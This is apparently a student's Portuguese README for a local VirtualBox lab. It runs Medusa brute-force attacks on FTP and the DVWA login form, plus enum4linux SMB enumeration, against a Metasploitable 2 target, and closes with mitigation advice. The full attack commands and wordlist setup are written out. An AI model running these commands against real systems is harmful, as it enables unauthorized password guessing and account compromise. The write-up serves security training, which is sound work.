# Kali-medusa-bruteforce-lab
Laboratório prático de auditoria de segurança em ambiente controlado (VirtualBox / rede Host-Only `192.168.56.0/24`), cobrindo enumeração SMB, montagem de wordlists, brute force HTTP com **Medusa** e análise de falhas de configuração.

> **Aviso ético:** Todo o laboratório foi executado exclusivamente em máquinas virtuais locais (Kali Linux como atacante e Metasploitable 2 como alvo).

## Ambiente e Topologia
- **Atacante:** Kali Linux (Zsh/Bash)
- **Alvo do laboratório:** Metasploitable 2 — `192.168.56.101` *(referência da aula: `192.168.56.102`)*
- **Serviços avaliados:** HTTP (`/dvwa/login.php`), FTP e SMB/NetBIOS (`enum4linux`)

## 1. Criação de Wordlists
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

## 2. Brute Force Com Medusa
Comando utilizados no terminal do atacante:
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6

## 3. Enumeração SMB e Password Spraying
enum4linux -a 192.168.56.101 | tee enum4_output.txt
Duante a execução, algumas consultas exigiram senha, no meu caso ao digitar enter, consegui continuar.


## 4. Limitações do Medusa e Observações:
Latência, bloqueios/rate-limiting, CSRF tokens ou redirecionamentos em formulários web reduzem a eficácia de força bruta simples.
Diferenças de versão de Samba/SMB e atribuição DHCP em redes Host-Only explicam variações de IP e respostas entre VMs.

## 5. Mitigações Recomendadas.
Autenticação: MFA, políticas de senha fortes e bloqueio progressivo/CAPTCHA após tentativas falhas.
SMB/Rede: desabilitar SMBv1 e null sessions desnecessárias; restringir compartilhamentos (ADMIN$, diretórios) ao mínimo privilégio.


   
